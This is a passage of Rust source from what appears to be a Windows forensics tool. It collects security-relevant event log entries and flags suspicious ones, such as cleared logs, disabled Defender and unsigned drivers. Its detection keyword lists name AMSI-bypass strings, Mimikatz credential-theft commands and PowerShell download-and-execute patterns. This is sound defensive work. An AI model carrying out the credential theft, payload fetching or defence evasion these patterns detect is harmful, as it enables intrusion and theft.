//! The important entries of the Windows event logs over the last 30 days: services installed,
//! scheduled tasks created or changed, what Microsoft Defender found and protections turned off,
//! logs cleared, accounts created, changed, given a new password or added to powerful groups,
//! Remote Desktop logons, logons with explicit credentials, bursts of failed logons, processes
//! created (when Windows audits them), the audit policy and the system time changed, network
//! shares accessed, services whose start type changed, the PowerShell script blocks Windows flags,
//! and, when Sysmon is installed, what it saw: processes created, network connections, drivers
//! loaded, threads started in other processes, the memory of lsass read, WMI subscriptions and
//! process tampering. One system item per event ("events"); failed logons and network share
//! accesses grouped by day, account (and share). Frequent events are capped (the newest kept) and
//! are noise in comparisons unless they deserve a look.
//!
//! When a log was cleared, the important events it erased that a shadow copy made before still
//! holds are read back from it (see `erased`): they say so in "Read back from", and the clearing
//! says how many in "Read back".
//!
//! The Security log and the Sysmon log can be read only by administrators: without them, one item
//! keyed "<log> (could not be read)" says so, and comparisons leave that log out when only one of
//! the two snapshots could read it.

use std::collections::BTreeMap;

use super::erased::ReadBack;
use super::important_events::{read_events, EventQuery, EventRecord};
use crate::compare::Version;
use crate::model::{Change, ChangeKind, SysItem, UNREADABLE};
use crate::rules;

/// How far back the logs are read.
pub const DAYS: u32 = 30;

const SYSTEM: &str = "System";
const SECURITY: &str = "Security";
const DEFENDER: &str = "Microsoft-Windows-Windows Defender/Operational";
const TASKS: &str = "Microsoft-Windows-TaskScheduler/Operational";
const POWERSHELL: &str = "Microsoft-Windows-PowerShell/Operational";
const SYSMON: &str = "Microsoft-Windows-Sysmon/Operational";

/// Processes created kept at most, the newest (there can be thousands a day).
const MAX_PROCESSES: usize = 300;
/// Logons with explicit credentials kept at most.
const MAX_EXPLICIT_LOGONS: usize = 200;
/// Network share accesses read at most, before they are grouped.
const MAX_SHARE_ACCESSES: usize = 2000;
const MAX_SHARE_FILE_ACCESSES: usize = 5000;
/// Sysmon: processes created and network connections kept at most, and the other kinds.
const MAX_SYSMON_FREQUENT: usize = 300;
const MAX_SYSMON: usize = 200;
const MAX_SYSMON_WMI: usize = 100;

const QUERIES: &[EventQuery] = &[
    EventQuery { channel: SYSTEM, ids: &[7045, 104], filter: "", level_max: 0, max: 300 },
    EventQuery { channel: SYSTEM, ids: &[7040], filter: "", level_max: 0, max: 300 },
    EventQuery { channel: SECURITY, ids: &[1102, 4698, 4720, 4728, 4732, 4756], filter: "", level_max: 0, max: 300 },
    EventQuery { channel: SECURITY, ids: &[4697, 4702, 4719, 4724, 4738, 4616], filter: "", level_max: 0, max: 300 },
    EventQuery { channel: SECURITY, ids: &[4624], filter: "EventData[Data[@Name='LogonType']='10']", level_max: 0, max: 100 },
    EventQuery { channel: SECURITY, ids: &[4625], filter: "", level_max: 0, max: 5000 },
    EventQuery { channel: SECURITY, ids: &[4688], filter: "", level_max: 0, max: MAX_PROCESSES },
    EventQuery { channel: SECURITY, ids: &[4648], filter: "", level_max: 0, max: MAX_EXPLICIT_LOGONS },
    EventQuery { channel: SECURITY, ids: &[5140], filter: "", level_max: 0, max: MAX_SHARE_ACCESSES },
    EventQuery { channel: SECURITY, ids: &[5145], filter: "", level_max: 0, max: MAX_SHARE_FILE_ACCESSES },
    EventQuery { channel: DEFENDER, ids: &[1116, 1117, 5001, 5007, 5010, 5012], filter: "", level_max: 0, max: 300 },
    EventQuery { channel: TASKS, ids: &[106], filter: "", level_max: 0, max: 200 },
    EventQuery { channel: POWERSHELL, ids: &[4104], filter: "", level_max: 3, max: 50 },
    EventQuery { channel: SYSMON, ids: &[1], filter: "", level_max: 0, max: MAX_SYSMON_FREQUENT },
    EventQuery { channel: SYSMON, ids: &[3], filter: "", level_max: 0, max: MAX_SYSMON_FREQUENT },
    EventQuery { channel: SYSMON, ids: &[6], filter: "", level_max: 0, max: MAX_SYSMON },
    EventQuery { channel: SYSMON, ids: &[8], filter: "", level_max: 0, max: MAX_SYSMON },
    EventQuery {
        channel: SYSMON,
        ids: &[10],
        filter: r"EventData[Data[@Name='TargetImage']='C:\Windows\system32\lsass.exe' or Data[@Name='TargetImage']='C:\Windows\System32\lsass.exe' or Data[@Name='TargetImage']='C:\WINDOWS\system32\lsass.exe']",
        level_max: 0,
        max: MAX_SYSMON,
    },
    EventQuery { channel: SYSMON, ids: &[19, 20, 21], filter: "", level_max: 0, max: MAX_SYSMON_WMI },
    EventQuery { channel: SYSMON, ids: &[25], filter: "", level_max: 0, max: MAX_SYSMON },
];

/// The first release that read the events added since 1.4.0, and the kinds it added: (short log
/// name, ids; empty = the whole log).
const NEW_EVENTS_SINCE: Version = Version::Release("1.5.0");
const NEW_EVENTS: &[(&str, &[u32])] =
    &[(SECURITY, &[4688, 4648, 4697, 4702, 4719, 4724, 4738, 4616, 5140, 5145]), (SYSTEM, &[7040]), ("Sysmon", &[])];

/// On an event erased by a clearing of its log: the shadow copy it was read back from.
pub const READ_BACK_FROM: &str = "Read back from";
/// On a log-clear event: how many of the important events it erased were read back, and from where.
pub const READ_BACK: &str = "Read back";
/// The first release that read erased events back.
const READ_BACK_SINCE: Version = Version::Release("1.6.0");

/// Services that protect the PC, by service name: disabling one deserves a look.
const SECURITY_SERVICES: &[&str] = &["WinDefend", "Sense", "wscsvc", "mpssvc", "EventLog", "Sysmon", "Sysmon64", "WdNisSvc", "SecurityHealthService"];
/// "Disabled" as the Service Control Manager writes it in event 7040, in the languages of Windows
/// it is most often installed in (the event gives it in the language of the PC).
const DISABLED_WORDS: &[&str] = &[
    "disabled", "désactivé", "deaktiviert", "deshabilitado", "disabilitato", "desabilitado", "desativado", "uitgeschakeld",
    "wyłączony", "отключена", "inaktiverad", "deaktiveret", "deaktivert", "poistettu käytöstä", "zakázáno", "devre dışı", "無効",
    "禁用", "已停用", "사용 안 함",
];
/// Programs that keep the clock on time (the Windows Time service runs in svchost.exe), and the
/// smallest change of the system time worth a look, in seconds.
const TIME_KEEPERS: &[&str] = &["svchost.exe", "vmtoolsd.exe", "vboxservice.exe", "vmicsvc.exe"];
const BIG_TIME_CHANGE: i64 = 300;

/// Failed logons of one account on one day from this many on deserve a look.
const MANY_FAILURES: u64 = 10;
/// Longest text kept from one field of an event (script blocks, task definitions).
const MAX_FIELD: usize = 600;

/// Groups whose members have power over the PC, by well-known SID (their names depend on the
/// language of Windows).
const POWERFUL_GROUPS: &[&str] = &[
    "S-1-5-32-544", // Administrators
    "S-1-5-32-551", // Backup Operators
    "S-1-5-32-555", // Remote Desktop Users
    "S-1-5-32-578", // Hyper-V Administrators
    "S-1-5-32-580", // Remote Management Users
];

/// What an event means, in a few words.
fn label(channel: &str, id: u32) -> &'static str {
    match (channel, id) {
        (SYSTEM, 7045) => "Service installed",
        (SYSTEM, 104) | (SECURITY, 1102) => "Event log cleared",
        (SECURITY, 4698) | (TASKS, 106) => "Scheduled task created",
        (DEFENDER, 1116) => "Microsoft Defender detected a threat",
        (DEFENDER, 1117) => "Microsoft Defender acted against a threat",
        (DEFENDER, 5001) => "Microsoft Defender real-time protection turned off",
        (DEFENDER, 5007) => "Microsoft Defender settings changed",
        (DEFENDER, 5010) => "Microsoft Defender scanning for spyware turned off",
        (DEFENDER, 5012) => "Microsoft Defender scanning for viruses turned off",
        (SECURITY, 4720) => "User account created",
        (SECURITY, 4728 | 4732 | 4756) => "Account added to a group",
        (SECURITY, 4624) => "Remote Desktop logon",
        (SECURITY, 4625) => "Failed logons",
        (POWERSHELL, 4104) => "PowerShell script block flagged by Windows",
        (SECURITY, 4688) | (SYSMON, 1) => "Process created",
        (SECURITY, 4648) => "Logon with explicit credentials",
        (SECURITY, 4697) => "Service installed",
        (SECURITY, 4702) => "Scheduled task updated",
        (SECURITY, 4719) => "Audit policy changed",
        (SECURITY, 4724) => "Password reset by another account",
        (SECURITY, 4738) => "User account changed",
        (SECURITY, 4616) => "System time changed",
        (SECURITY, 5140) => "Network share accessed",
        (SECURITY, 5145) => "File of a network share accessed",
        (SYSTEM, 7040) => "Service start type changed",
        (SYSMON, 3) => "Network connection",
        (SYSMON, 6) => "Driver loaded",
        (SYSMON, 8) => "Thread started in another process",
        (SYSMON, 10) => "Memory of lsass opened",
        (SYSMON, 19) => "WMI event filter",
        (SYSMON, 20) => "WMI event consumer",
        (SYSMON, 21) => "WMI filter bound to a consumer",
        (SYSMON, 25) => "Process tampering",
        _ => "Event",
    }
}

/// The data worth keeping, under readable names: (name in the event, shown as).
fn fields(channel: &str, id: u32) -> &'static [(&'static str, &'static str)] {
    match (channel, id) {
        (SYSTEM, 7045) => &[
            ("ServiceName", "Service"),
            ("ImagePath", "Program"),
            ("ServiceType", "Type"),
            ("StartType", "Start mode"),
            ("AccountName", "Account"),
        ],
        (SYSTEM, 104) => &[("Channel", "Cleared log")],
        (SECURITY, 4698) => &[("TaskName", "Task"), ("TaskContent", "Definition")],
        (TASKS, 106) => &[("TaskName", "Task"), ("UserContext", "By")],
        (DEFENDER, 1116 | 1117) => &[
            ("Threat Name", "Threat"),
            ("Severity Name", "Severity"),
            ("Category Name", "Category"),
            ("Path", "Path"),
            ("Process Name", "Process"),
            ("Action Name", "Action"),
        ],
        (DEFENDER, 5007) => &[("Old Value", "Before"), ("New Value", "After")],
        (SECURITY, 4720) => &[("TargetUserName", "Account")],
        (SECURITY, 4728 | 4732 | 4756) => &[("MemberName", "Member"), ("MemberSid", "Member SID"), ("TargetUserName", "Group"), ("TargetSid", "Group SID")],
        (SECURITY, 4624) => &[("TargetUserName", "Account"), ("IpAddress", "From"), ("WorkstationName", "Computer")],
        (POWERSHELL, 4104) => &[("ScriptBlockText", "Script"), ("Path", "File")],
        (SECURITY, 4688) => &[("NewProcessName", "Program"), ("CommandLine", "Command line"), ("ParentProcessName", "Parent")],
        (SECURITY, 4648) => &[("TargetServerName", "Server"), ("ProcessName", "Program"), ("IpAddress", "From")],
        (SECURITY, 4697) => &[
            ("ServiceName", "Service"),
            ("ServiceFileName", "Program"),
            ("ServiceType", "Type"),
            ("ServiceStartType", "Start mode"),
            ("ServiceAccount", "Account"),
        ],
        (SECURITY, 4702) => &[("TaskName", "Task"), ("TaskContentNew", "Definition")],
        (SECURITY, 4719) => &[("SubcategoryGuid", "Subcategory")],
        (SECURITY, 4616) => &[("PreviousTime", "Before"), ("NewTime", "After"), ("ProcessName", "Program")],
        (SYSTEM, 7040) => &[("param1", "Service"), ("param2", "Before"), ("param3", "After"), ("param4", "Service name")],
        (SYSMON, 1) => &[("Image", "Program"), ("CommandLine", "Command line"), ("ParentImage", "Parent"), ("User", "By"), ("Hashes", "Hashes")],
        (SYSMON, 3) => &[
            ("Image", "Program"),
            ("DestinationIp", "To"),
            ("DestinationHostname", "Host"),
            ("DestinationPort", "Port"),
            ("Protocol", "Protocol"),
            ("User", "By"),
        ],
        (SYSMON, 6) => &[("ImageLoaded", "Driver"), ("Signed", "Signed"), ("Signature", "Signature"), ("SignatureStatus", "Signature status"), ("Hashes", "Hashes")],
        (SYSMON, 8) => &[("SourceImage", "Program"), ("TargetImage", "Target"), ("StartModule", "Start module"), ("StartFunction", "Start function")],
        (SYSMON, 10) => &[("SourceImage", "Program"), ("TargetImage", "Target"), ("GrantedAccess", "Access")],
        (SYSMON, 19) => &[("Name", "Name"), ("Query", "Query"), ("Operation", "Operation"), ("User", "By")],
        (SYSMON, 20) => &[("Name", "Name"), ("Type", "Type"), ("Destination", "Command"), ("Operation", "Operation"), ("User", "By")],
        (SYSMON, 21) => &[("Consumer", "Consumer"), ("Filter", "Filter"), ("Operation", "Operation"), ("User", "By")],
        (SYSMON, 25) => &[("Image", "Program"), ("Type", "Tampering"), ("User", "By")],
        _ => &[],
    }
}

/// "Security", "Defender", "Task Scheduler", "PowerShell": the log, short.
fn log_name(channel: &str) -> &str {
    match channel {
        DEFENDER => "Microsoft Defender",
        TASKS => "Task Scheduler",
        POWERSHELL => "PowerShell",
        SYSMON => "Sysmon",
        c => c,
    }
}

fn get<'a>(e: &'a EventRecord, name: &str) -> &'a str {
    e.data.iter().find(|(k, _)| k == name).map(|(_, v)| v.trim()).unwrap_or("")
}

/// "DOMAIN\user", or one of them.
fn account(domain: &str, user: &str) -> String {
    match (domain.is_empty() || domain == "-", user.is_empty() || user == "-") {
        (_, true) => String::new(),
        (true, false) => user.to_string(),
        (false, false) => format!("{}\\{}", domain, user),
    }
}

/// Who did it, when the event says.
fn by(e: &EventRecord) -> String {
    account(get(e, "SubjectDomainName"), get(e, "SubjectUserName"))
}

/// What the key of an event names: its service, task, threat, account...
fn subject(it: &SysItem) -> String {
    if let (Some(m), Some(g)) = (it.get("Member"), it.get("Group")) {
        return crate::text::cut(&format!("{} → {}", m, g), 80);
    }
    ["Service", "Task", "Threat", "Account", "Member", "Group", "Cleared log", "File", "Program", "Driver", "Name", "Consumer", "Subcategory"]
        .iter()
        .find_map(|k| it.get(k).filter(|v| !v.is_empty()))
        .map(|v| crate::text::cut(v, 80))
        .unwrap_or_default()
}

fn item(e: &EventRecord) -> SysItem {
    let what = label(&e.channel, e.id);
    let time = crate::win::format_filetime(e.time);
    let mut it = SysItem::new("events", "");
    it.set("Time", time.as_str());
    it.set("Event", what);
    it.set("Log", log_name(&e.channel));
    it.set("Event ID", e.id.to_string());
    for (name, shown) in fields(&e.channel, e.id) {
        let v = get(e, name);
        if !v.is_empty() && v != "-" {
            it.set(shown, crate::text::cut(v, MAX_FIELD));
        }
    }
    let who = by(e);
    if !who.is_empty() {
        it.set("By", who);
    }
    match (e.channel.as_str(), e.id) {
        (SECURITY, 4624 | 4648 | 4724 | 4738) => it.set("Account", account(get(e, "TargetDomainName"), get(e, "TargetUserName"))),
        (SECURITY, 1102) => it.set("Cleared log", SECURITY),
        (SECURITY, 4719) => it.set("Changes", audit_changes(get(e, "AuditPolicyChanges"))),
        // Judged on the whole script, of which only the start is kept
        (POWERSHELL, 4104) => {
            if let Some(c) = script_concern(get(e, "ScriptBlockText")) {
                it.set("Concern", c);
            }
        }
        _ => {}
    }
    // Local accounts added to a group come with their SID only
    if it.get("Member").is_none() {
        if let Some(sid) = it.get("Member SID").map(str::to_string) {
            it.set("Member", super::policies::account_name(&sid).unwrap_or(sid));
        }
    }
    let about = subject(&it);
    it.key = format!(
        "{} · {}{} ({} #{})",
        time,
        what,
        if about.is_empty() { String::new() } else { format!(": {}", about) },
        log_name(&e.channel),
        e.record_id
    );
    it
}

const SCRIPT_AMSI: &str = "PowerShell ran a script that tries to turn off the antivirus scan of scripts (AMSI)";
const SCRIPT_MIMIKATZ: &str = "PowerShell ran a password theft tool (Mimikatz)";
const SCRIPT_DOWNLOAD: &str = "PowerShell downloaded code and ran it";
const SCRIPT_MEMORY: &str = "PowerShell loaded code straight into memory (a way to run malware without a file)";
const SCRIPT_HIDDEN: &str = "PowerShell decoded hidden code and ran it";
const SCRIPT_CONCERNS: &[&str] = &[SCRIPT_AMSI, SCRIPT_MIMIKATZ, SCRIPT_DOWNLOAD, SCRIPT_MEMORY, SCRIPT_HIDDEN];

/// Windows logs as a warning every script block with a word it finds suspicious, and many
/// legitimate tools use such words: these signs are much rarer outside malware.
pub(crate) fn script_concern(script: &str) -> Option<&'static str> {
    let s = script.to_lowercase();
    let any = |words: &[&str]| words.iter().any(|w| s.contains(w));
    let runs = any(&["iex ", "iex(", "|iex", "| iex", "invoke-expression", "[scriptblock]::create"]);
    if any(&["amsiinitfailed", "amsiutils", "amsiscanbuffer"]) {
        Some(SCRIPT_AMSI)
    } else if any(&["invoke-mimikatz", "sekurlsa::", "lsadump::", "kerberos::golden"]) {
        Some(SCRIPT_MIMIKATZ)
    } else if runs && any(&["downloadstring", "downloaddata", "downloadfile", "invoke-webrequest", "invoke-restmethod", "net.webclient", "iwr ", "irm "]) {
        Some(SCRIPT_DOWNLOAD)
    } else if any(&["virtualalloc", "virtualprotect"]) && any(&["createthread", "getdelegateforfunctionpointer"]) {
        Some(SCRIPT_MEMORY)
    } else if s.contains("frombase64string") && (runs || any(&["[reflection.assembly]::load", "gzipstream", "deflatestream"])) {
        Some(SCRIPT_HIDDEN)
    } else {
        None
    }
}

/// "%%8448, %%8451" (the changes of event 4719) in words.
fn audit_changes(codes: &str) -> String {
    codes
        .split(',')
        .map(str::trim)
        .filter(|c| !c.is_empty() && *c != "-")
        .map(|c| match c {
            "%%8448" => "Success removed",
            "%%8449" => "Success added",
            "%%8450" => "Failure removed",
            "%%8451" => "Failure added",
            other => other,
        })
        .collect::<Vec<_>>()
        .join(", ")
}

/// Microsoft Defender logs every change of its settings: only exclusions and protections turned
/// off are kept. Sysmon's accesses to lsass are kept only when they are (the query asks for them
/// in the usual cases of the path).
fn keep(e: &EventRecord) -> bool {
    if e.channel == SYSMON && e.id == 10 {
        return get(e, "TargetImage").to_lowercase().ends_with(r"\lsass.exe");
    }
    if !(e.channel == DEFENDER && e.id == 5007) {
        return true;
    }
    let v = format!("{} {}", get(e, "Old Value"), get(e, "New Value")).to_lowercase();
    v.contains("\\exclusions\\") || v.contains("disable") || v.contains("tamperprotection")
}

/// Network share accesses (5140) and accesses to files of shares (5145), one item per kind,
/// local day, share and account: (id, day, share, account) -> (count, latest time, sources).
fn share_accesses(events: &[&EventRecord]) -> Vec<SysItem> {
    #[derive(Default)]
    struct Day {
        count: u64,
        latest: u64,
        from: Vec<String>,
    }
    let mut days: BTreeMap<(u32, String, String, String), Day> = BTreeMap::new();
    for e in events {
        let time = crate::win::format_filetime(e.time);
        let day = time.get(..10).unwrap_or("").to_string();
        let who = by(e);
        let share = get(e, "ShareName").to_string();
        let d = days.entry((e.id, day, share, if who.is_empty() { "(no name)".into() } else { who })).or_default();
        d.count += 1;
        d.latest = d.latest.max(e.time);
        let src = get(e, "IpAddress");
        if !src.is_empty() && src != "-" && d.from.len() < 5 && !d.from.iter().any(|x| x == src) {
            d.from.push(src.to_string());
        }
    }
    days.into_iter()
        .map(|((id, day, share, who), d)| {
            let what = label(SECURITY, id);
            let mut it = SysItem::new("events", format!("{} · {}: {} by {} ({})", day, what, share, who, log_name(SECURITY)));
            it.set("Time", crate::win::format_filetime(d.latest));
            it.set("Event", what);
            it.set("Log", log_name(SECURITY));
            it.set("Event ID", id.to_string());
            it.set("Share", share);
            it.set("Account", who);
            it.set("Accesses", d.count.to_string());
            if !d.from.is_empty() {
                it.set("From", d.from.join(", "));
            }
            it
        })
        .collect()
}

/// Events grouped rather than kept one by one.
fn grouped(e: &EventRecord) -> bool {
    e.channel == SECURITY && matches!(e.id, 4625 | 5140 | 5145)
}

/// Failed logons, one item per local day and account: (day, account) -> (count, latest time,
/// sources, logon types).
fn failed_logons(events: &[&EventRecord]) -> Vec<SysItem> {
    #[derive(Default)]
    struct Day {
        count: u64,
        latest: u64,
        from: Vec<String>,
        types: Vec<String>,
    }
    let mut days: BTreeMap<(String, String), Day> = BTreeMap::new();
    for e in events {
        let time = crate::win::format_filetime(e.time);
        let day = time.get(..10).unwrap_or("").to_string();
        let who = account(get(e, "TargetDomainName"), get(e, "TargetUserName"));
        let d = days.entry((day, if who.is_empty() { "(no name)".into() } else { who })).or_default();
        d.count += 1;
        d.latest = d.latest.max(e.time);
        for src in [get(e, "IpAddress"), get(e, "WorkstationName")] {
            if !src.is_empty() && src != "-" && d.from.len() < 5 && !d.from.iter().any(|x| x == src) {
                d.from.push(src.to_string());
            }
        }
        let t = get(e, "LogonType");
        if !t.is_empty() && !d.types.iter().any(|x| x == t) {
            d.types.push(t.to_string());
        }
    }
    days.into_iter()
        .map(|((day, who), d)| {
            let mut it = SysItem::new("events", format!("{} · Failed logons: {} ({})", day, who, log_name(SECURITY)));
            it.set("Time", crate::win::format_filetime(d.latest));
            it.set("Event", label(SECURITY, 4625));
            it.set("Log", log_name(SECURITY));
            it.set("Event ID", "4625");
            it.set("Account", who);
            it.set("Failed logons", d.count.to_string());
            if !d.from.is_empty() {
                it.set("From", d.from.join(", "));
            }
            if !d.types.is_empty() {
                it.set("Logon types", d.types.join(", "));
            }
            it
        })
        .collect()
}

/// The important events of the last DAYS days.
pub fn important_events() -> Vec<SysItem> {
    let scan = read_events(QUERIES, DAYS);
    let back = super::erased::read_back(&super::erased::clearings(&scan.events), QUERIES, DAYS);
    let mut out: Vec<SysItem> = Vec::new();
    let failures: Vec<&EventRecord> = scan.events.iter().filter(|e| e.channel == SECURITY && e.id == 4625).collect();
    let shares: Vec<&EventRecord> = scan.events.iter().filter(|e| e.channel == SECURITY && matches!(e.id, 5140 | 5145)).collect();
    out.extend(scan.events.iter().filter(|e| !grouped(e) && keep(e)).map(|e| {
        let mut it = item(e);
        if let Some(note) = read_back_note(e, &back) {
            it.set(READ_BACK, note);
        }
        it
    }));
    out.extend(failed_logons(&failures));
    out.extend(share_accesses(&shares));
    out.extend(read_back_items(&back));
    for (channel, why) in &scan.problems {
        if why.contains("not found on this PC") {
            continue;
        }
        let key = format!("{} log {}", log_name(channel), UNREADABLE);
        if out.iter().any(|i| i.key == key) {
            continue;
        }
        let mut it = SysItem::new("events", key);
        it.set("Log", log_name(channel));
        it.set("Reason", why.as_str());
        out.push(it);
    }
    out
}

/// On a log-clear event: how many of the important events it erased were read back, from which
/// shadow copies.
fn read_back_note(e: &EventRecord, back: &[ReadBack]) -> Option<String> {
    let log = match (e.channel.as_str(), e.id) {
        (SECURITY, 1102) => SECURITY,
        (SYSTEM, 104) => get(e, "Channel"),
        _ => return None,
    };
    let erased: Vec<&ReadBack> = back.iter().filter(|b| b.erased == e.time && b.event.channel == log).collect();
    let mut shadows: Vec<&str> = erased.iter().map(|b| b.shadow.as_str()).collect();
    shadows.sort_unstable();
    shadows.dedup();
    (!erased.is_empty()).then(|| {
        format!(
            "{} of the important events it erased, from the shadow {} of {}",
            erased.len(),
            if shadows.len() == 1 { "copy" } else { "copies" },
            shadows.join(", ")
        )
    })
}

/// The events read back from shadow copies, as the live ones (failed logons and network share
/// accesses grouped apart from those of the live log), each saying where it comes from.
fn read_back_items(back: &[ReadBack]) -> Vec<SysItem> {
    let from = |b: &ReadBack| format!("the shadow copy of {} (the {} log was cleared on {})", b.shadow, log_name(&b.event.channel), crate::win::format_filetime(b.erased));
    let mut out: Vec<SysItem> = back
        .iter()
        .filter(|b| !grouped(&b.event) && keep(&b.event))
        .map(|b| {
            let mut it = item(&b.event);
            it.set(READ_BACK_FROM, from(b));
            // An older clearing, which the last one erased
            if let Some(note) = read_back_note(&b.event, back) {
                it.set(READ_BACK, note);
            }
            it
        })
        .collect();
    let in_groups: Vec<&ReadBack> = back.iter().filter(|b| grouped(&b.event)).collect();
    let mut sources: Vec<String> = in_groups.iter().map(|b| from(b)).collect();
    sources.sort();
    sources.dedup();
    let failures: Vec<&EventRecord> = in_groups.iter().map(|b| &b.event).filter(|e| e.id == 4625).collect();
    let shares: Vec<&EventRecord> = in_groups.iter().map(|b| &b.event).filter(|e| matches!(e.id, 5140 | 5145)).collect();
    out.extend(failed_logons(&failures).into_iter().chain(share_accesses(&shares)).map(|mut it| {
        it.key.push_str(" · read back");
        it.set(READ_BACK_FROM, sources.join("; "));
        it
    }));
    out
}

/// The logs an item says could not be read.
fn unread_logs(v: &[SysItem]) -> Vec<String> {
    v.iter().filter(|i| i.category == "events" && i.key.ends_with(UNREADABLE)).filter_map(|i| i.get("Log").map(str::to_string)).collect()
}

/// When only one of two snapshots could read a log (the Security log needs administrator
/// rights), both leave it out, so that its events do not show as added or deleted. Returns the
/// logs left out.
pub fn drop_unread(sa: &mut Vec<SysItem>, sb: &mut Vec<SysItem>) -> Vec<String> {
    let (ua, ub) = (unread_logs(sa), unread_logs(sb));
    let mut left: Vec<String> = ua.iter().chain(&ub).filter(|l| !(ua.contains(l) && ub.contains(l))).cloned().collect();
    left.sort();
    left.dedup();
    if left.is_empty() {
        return left;
    }
    for v in [sa, sb] {
        v.retain(|i| i.category != "events" || !i.get("Log").is_some_and(|l| left.iter().any(|x| x == l)));
    }
    left
}

/// When the older snapshot was taken by a version of DeltaScope that did not look for the kinds
/// of events added since (processes created, Sysmon...), both sides leave them out, so that they
/// do not show as added. Returns what the warning calls them, when some were left out.
pub fn drop_unrecorded(older: Version, sa: &mut Vec<SysItem>, sb: &mut Vec<SysItem>) -> Option<&'static str> {
    if !older.before(NEW_EVENTS_SINCE) {
        return None;
    }
    let new = |i: &SysItem| {
        let log = i.get("Log").unwrap_or("");
        let id: u32 = i.get("Event ID").and_then(|n| n.parse().ok()).unwrap_or(0);
        i.category == "events" && NEW_EVENTS.iter().any(|(l, ids)| *l == log && (ids.is_empty() || ids.contains(&id)))
    };
    let mut dropped = false;
    for v in [sa, sb] {
        let n = v.len();
        v.retain(|i| !new(i));
        dropped |= v.len() < n;
    }
    dropped.then_some("the kinds of important events it did not look for (processes created, network shares accessed, Sysmon...)")
}

/// When the older snapshot was taken by a version of DeltaScope that did not read back the events
/// a clearing erased, both sides leave them out, and what the clearings say about them, so that
/// they do not show as added. Returns what the warning calls them, when some were left out.
pub fn drop_read_back(older: Version, sa: &mut Vec<SysItem>, sb: &mut Vec<SysItem>) -> Option<&'static str> {
    if !older.before(READ_BACK_SINCE) {
        return None;
    }
    let mut dropped = false;
    for v in [sa, sb] {
        let n = v.len();
        v.retain(|i| i.category != "events" || i.get(READ_BACK_FROM).is_none());
        dropped |= v.len() < n;
        for it in v.iter_mut().filter(|i| i.category == "events") {
            it.props.remove(READ_BACK);
        }
    }
    dropped.then_some("the important events read back from shadow copies after their log was cleared")
}

/// A service whose program runs a command, a script or a program from a user folder
/// (`program` is lower case).
fn suspicious_service(program: &str) -> bool {
    rules::script_reason(program).is_some()
        || program.contains("cmd.exe")
        || program.contains("%comspec%")
        || program.contains("\\admin$")
        || rules::command_files(program).iter().any(|f| rules::in_user_writable(f))
}

/// "2026-12-19T20:50:00.1234567Z" -> seconds since 1970 (UTC).
fn iso_seconds(s: &str) -> Option<i64> {
    let b = s.trim().as_bytes();
    let num = |r: std::ops::Range<usize>| std::str::from_utf8(b.get(r)?).ok()?.parse::<i64>().ok();
    let (y, m, d) = (num(0..4)?, num(5..7)?, num(8..10)?);
    let (h, mi, sec) = (num(11..13)?, num(14..16)?, num(17..19)?);
    // Days from 1970-01-01 to the date (proleptic Gregorian calendar)
    let (y2, m2) = if m <= 2 { (y - 1, m + 9) } else { (y, m - 3) };
    let era = y2.div_euclid(400);
    let yoe = y2 - era * 400;
    let doy = (153 * m2 + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    Some((era * 146_097 + doe - 719_468) * 86_400 + h * 3600 + mi * 60 + sec)
}

/// The system time was set by something else than a program that keeps the clock on time, by
/// more than a few minutes.
fn odd_time_change(it: &SysItem) -> bool {
    let program = it.get("Program").unwrap_or("").to_lowercase();
    if program.is_empty() || program == "-" || TIME_KEEPERS.iter().any(|k| crate::model::path_file_name(&program) == *k) {
        return false;
    }
    match (it.get("Before").and_then(iso_seconds), it.get("After").and_then(iso_seconds)) {
        (Some(a), Some(b)) => (b - a).abs() >= BIG_TIME_CHANGE,
        _ => true,
    }
}

/// "\\*\C$" or "\\*\ADMIN$".
fn admin_share(share: &str) -> bool {
    let name = share.rsplit('\\').next().unwrap_or("");
    name.eq_ignore_ascii_case("ADMIN$") || (name.len() == 2 && name.as_bytes()[0].is_ascii_alphabetic() && name.ends_with('$'))
}

/// An address of this PC itself.
fn local_address(a: &str) -> bool {
    a.is_empty() || a == "-" || a == "::1" || a.starts_with("127.") || a.eq_ignore_ascii_case("localhost")
}

/// Events seen often, which are noise in comparisons unless they deserve a look.
fn frequent(it: &SysItem) -> bool {
    let id: u32 = it.get("Event ID").and_then(|n| n.parse().ok()).unwrap_or(0);
    match it.get("Log").unwrap_or("") {
        "PowerShell" => id == 4104,
        SECURITY => matches!(id, 4625 | 4688 | 4648 | 4738 | 4616 | 5140 | 5145),
        SYSTEM => id == 7040,
        "Sysmon" => matches!(id, 1 | 3 | 6),
        _ => false,
    }
}

/// Why an event deserves a look.
pub fn reason(it: &SysItem) -> Option<&'static str> {
    if it.key.ends_with(UNREADABLE) {
        return None;
    }
    let id: u32 = it.get("Event ID")?.parse().ok()?;
    let log = it.get("Log").unwrap_or("");
    let lower = |k: &str| it.get(k).unwrap_or("").to_lowercase();
    match (log, id) {
        (SYSTEM, 7045) | (SECURITY, 4697) => suspicious_service(&lower("Program"))
            .then_some("A service that runs a command, a script or a program from a user folder was installed"),
        (SYSTEM, 104) | (SECURITY, 1102) => Some("An event log was cleared (often done to hide what happened)"),
        (SECURITY, 4698) | ("Task Scheduler", 106) => {
            rules::script_reason(&lower("Definition")).map(|_| "A scheduled task that starts a script or an encoded command was created")
        }
        (SECURITY, 4702) => rules::script_reason(&lower("Definition")).map(|_| "A scheduled task was changed to start a script or an encoded command"),
        (SECURITY, 4688) | ("Sysmon", 1) => rules::script_reason(&lower("Command line")),
        (SECURITY, 4719) if lower("Changes").contains("removed") => {
            Some("Auditing was turned off for part of the Security log (often done to hide what happens next)")
        }
        (SECURITY, 4724) => Some("The password of an account was reset by another account"),
        (SECURITY, 4616) if odd_time_change(it) => {
            Some("The system time was changed by a program other than the time service (it can make files and events look older or newer)")
        }
        (SECURITY, 5140 | 5145) if admin_share(it.get("Share").unwrap_or("")) && !it.get("From").unwrap_or("").split(", ").all(local_address) => {
            Some("An administrative share (C$, ADMIN$) was accessed from another PC: tools that take control of PCs copy their programs there")
        }
        (SYSTEM, 7040) => {
            let service = it.get("Service name").unwrap_or("");
            let after = lower("After");
            (SECURITY_SERVICES.iter().any(|s| s.eq_ignore_ascii_case(service)) && DISABLED_WORDS.iter().any(|w| after.contains(w)))
                .then_some("A security service (Microsoft Defender, the firewall, Windows Security Center, the event log, Sysmon...) was disabled")
        }
        ("Sysmon", 6) if lower("Signed") == "false" => Some("A driver that is not signed was loaded into the kernel"),
